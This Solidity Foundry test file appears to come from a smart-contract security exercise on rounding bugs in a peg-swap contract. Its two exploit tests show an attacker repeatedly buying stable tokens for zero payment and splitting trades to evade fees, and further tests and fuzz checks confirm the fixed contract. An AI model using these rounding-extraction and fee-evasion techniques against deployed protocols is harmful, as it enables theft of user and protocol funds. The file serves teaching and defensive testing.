// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {MockERC20} from "../../src/common/MockERC20.sol";
import {VulnerablePegSwap} from "../../src/07-rounding/VulnerablePegSwap.sol";
import {FixedPegSwap} from "../../src/07-rounding/FixedPegSwap.sol";

interface IPegSwap {
    function sellGem(uint256 gemIn) external returns (uint256);
    function buyStableExactOut(uint256 stableOut) external returns (uint256);
    function feesCollected() external view returns (uint256);
}

contract RoundingTest is Test {
    MockERC20 internal gem; // 6 decimals (USDC-like)
    MockERC20 internal stable; // 18 decimals (DAI-like)
    address internal attacker = makeAddr("attacker");

    uint256 internal constant SCALE = 1e12;

    function setUp() public {
        gem = new MockERC20("Gem", "GEM", 6);
        stable = new MockERC20("Stable", "STB", 18);
    }

    function _deploy(bool fixed_) internal returns (IPegSwap swap) {
        swap = fixed_
            ? IPegSwap(address(new FixedPegSwap(gem, stable)))
            : IPegSwap(address(new VulnerablePegSwap(gem, stable)));
        gem.mint(address(swap), 1_000_000e6);
        stable.mint(address(swap), 1_000_000e18);
        vm.startPrank(attacker);
        gem.approve(address(swap), type(uint256).max);
        stable.approve(address(swap), type(uint256).max);
        vm.stopPrank();
    }

    /// @dev Protocol value in 18-decimal units. Must never decrease through a swap.
    function _reserveValue(IPegSwap swap) internal view returns (uint256) {
        return gem.balanceOf(address(swap)) * SCALE + stable.balanceOf(address(swap));
    }

    // ---------------------------------------------------------------- vulnerable

    function test_exploit_exactOutRoundsDown_freeTokens() public {
        IPegSwap swap = _deploy(false);
        uint256 valueBefore = _reserveValue(swap);

        // Attacker holds ZERO gem and still extracts stable: 1e12 - 1 wei per call costs 0 gem.
        vm.startPrank(attacker);
        for (uint256 i; i < 1_000; ++i) {
            swap.buyStableExactOut(SCALE - 1);
        }
        vm.stopPrank();

        assertEq(gem.balanceOf(attacker), 0, "paid nothing");
        assertEq(stable.balanceOf(attacker), 1_000 * (SCALE - 1), "received ~0.001 stable for free");
        assertLt(_reserveValue(swap), valueBefore, "protocol value decreased");
        // Per call the leak is < 1 gem unit; the impact is bounded by (#calls * unit value),
        // which is why this class becomes critical when combined with a manipulable exchange
        // rate (large unit value) or batched calls on a cheap-gas chain.
    }

    function test_exploit_divideBeforeMultiply_feeEvasion() public {
        IPegSwap swap = _deploy(false);
        gem.mint(attacker, 10_000_000); // 10 gem

        // Split 10 gem into 1,000 trades of 9,999 units: each fee = 9,999 / 10,000 * 10 = 0.
        vm.startPrank(attacker);
        for (uint256 i; i < 1_000; ++i) {
            swap.sellGem(9_999);
        }
        vm.stopPrank();

        assertEq(swap.feesCollected(), 0, "no fee paid on ~10 gem of volume");
        // A single 9.999 gem trade would have paid 9_999_000 / 10_000 * 10 = 9_990 units.
    }

    // ---------------------------------------------------------------- fixed

    function test_fix_exactOutChargesAtLeastOneUnit() public {
        IPegSwap swap = _deploy(true);
        gem.mint(attacker, 10);
        vm.prank(attacker);
        uint256 paid = swap.buyStableExactOut(SCALE - 1);
        assertEq(paid, 2, "1 unit (rounded up) + 1 unit fee (rounded up)");
    }

    function test_fix_zeroBalanceAttackerReverts() public {
        IPegSwap swap = _deploy(true);
        vm.prank(attacker);
        vm.expectRevert(); // transferFrom of >= 1 unit fails: attacker has no gem
        swap.buyStableExactOut(SCALE - 1);
    }

    function test_fix_smallTradesStillPayFees() public {
        IPegSwap swap = _deploy(true);
        gem.mint(attacker, 10_000_000);
        vm.startPrank(attacker);
        for (uint256 i; i < 100; ++i) {
            swap.sellGem(9_999);
        }
        vm.stopPrank();
        assertEq(swap.feesCollected(), 100 * 10, "ceil(9_999 * 10 / 10_000) = 10 per trade");
    }

    /// @dev Fuzz: no exact-out swap can lower the protocol's reserve value.
    function testFuzz_fix_exactOutNeverLosesValue(uint256 stableOut) public {
        IPegSwap swap = _deploy(true);
        stableOut = bound(stableOut, 1, 100_000e18);
        gem.mint(attacker, 1_000_000e6);
        uint256 before = _reserveValue(swap);
        vm.prank(attacker);
        swap.buyStableExactOut(stableOut);
        assertGe(_reserveValue(swap), before);
    }

    /// @dev Fuzz: no exact-in swap can lower the protocol's reserve value.
    function testFuzz_fix_exactInNeverLosesValue(uint256 gemIn) public {
        IPegSwap swap = _deploy(true);
        gemIn = bound(gemIn, 2, 100_000e6);
        gem.mint(attacker, gemIn);
        uint256 before = _reserveValue(swap);
        vm.prank(attacker);
        swap.sellGem(gemIn);
        assertGe(_reserveValue(swap), before);
    }
}
